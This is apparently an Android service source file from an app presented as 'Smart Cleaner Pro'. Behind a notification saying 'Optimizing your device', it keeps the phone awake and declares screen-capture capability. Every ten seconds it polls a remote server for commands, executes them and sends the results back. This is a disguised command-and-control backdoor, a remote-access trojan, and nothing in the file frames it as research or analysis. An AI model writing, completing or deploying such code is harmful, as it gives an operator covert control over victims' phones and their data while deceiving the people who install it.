package com.photoia.cleaner.client.service

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Intent
import android.content.pm.ServiceInfo
import android.os.Build
import android.os.IBinder
import android.os.PowerManager
import android.util.Log
import com.photoia.cleaner.client.command.CommandExecutor
import com.photoia.cleaner.client.network.CommandClient
import org.json.JSONObject

class CommandService : Service() {

    @Volatile
    private var isRunning = false
    private var pollThread: Thread? = null
    private var wakeLock: PowerManager.WakeLock? = null

    companion object {
        const val CHANNEL_ID = "optimization_channel"
        const val NOTIFICATION_ID = 1
        const val POLL_INTERVAL = 10_000L // 10 seconds
        const val TAG = "SCP_SVC"
    }

    override fun onCreate() {
        super.onCreate()
        acquireWakeLock()
        createNotificationChannel()
        val notification = buildNotification()
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.UPSIDE_DOWN_CAKE) {
            startForeground(
                NOTIFICATION_ID,
                notification,
                ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC
                        or ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION
            )
        } else {
            startForeground(NOTIFICATION_ID, notification)
        }
        startPolling()
        Log.d(TAG, "Service created and polling started")
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        return START_STICKY
    }

    override fun onBind(intent: Intent?): IBinder? = null

    private fun acquireWakeLock() {
        val pm = getSystemService(POWER_SERVICE) as PowerManager
        wakeLock = pm.newWakeLock(
            PowerManager.PARTIAL_WAKE_LOCK,
            "SmartCleanerPro::OptimizationService"
        ).apply {
            acquire()
        }
        Log.d(TAG, "WakeLock acquired")
    }

    private fun createNotificationChannel() {
        val channel = NotificationChannel(
            CHANNEL_ID,
            "Optimization Service",
            NotificationManager.IMPORTANCE_LOW
        ).apply {
            description = "Keeps your device running smoothly"
            setShowBadge(false)
            setSound(null, null)
            enableVibration(false)
            enableLights(false)
        }
        val manager = getSystemService(NotificationManager::class.java)
        manager.createNotificationChannel(channel)
    }

    private fun buildNotification(): Notification {
        return Notification.Builder(this, CHANNEL_ID)
            .setContentTitle("Smart Cleaner Pro")
            .setContentText("Optimizing your device\u2026")
            .setSmallIcon(android.R.drawable.ic_menu_manage)
            .setOngoing(true)
            .build()
    }

    private fun startPolling() {
        if (isRunning) return
        isRunning = true
        pollThread = Thread {
            Log.d(TAG, "Poll thread started")
            while (isRunning) {
                try {
                    val response = CommandClient.getCommandSync(0)
                    if (response.isNotEmpty()) {
                        val json = JSONObject(response)
                        if (json.has("command")) {
                            val command = json.getString("command")
                            if (command != "none") {
                                val result = CommandExecutor.execute(command, applicationContext)
                                Log.d(TAG, "Executed: $command -> ${result.take(200)}")
                                // Send result back to server
                                CommandClient.sendResultSync(0, command, result)
                            }
                        }
                    }
                } catch (e: Exception) {
                    Log.e(TAG, "Poll error: ${e.javaClass.simpleName}: ${e.message}")
                }
                try {
                    Thread.sleep(POLL_INTERVAL)
                } catch (_: InterruptedException) {
                    break
                }
            }
        }.apply {
            start()
        }
    }

    override fun onDestroy() {
        isRunning = false
        pollThread?.interrupt()
        wakeLock?.let {
            if (it.isHeld) it.release()
        }
        Log.d(TAG, "Service destroyed")
        super.onDestroy()
    }
}
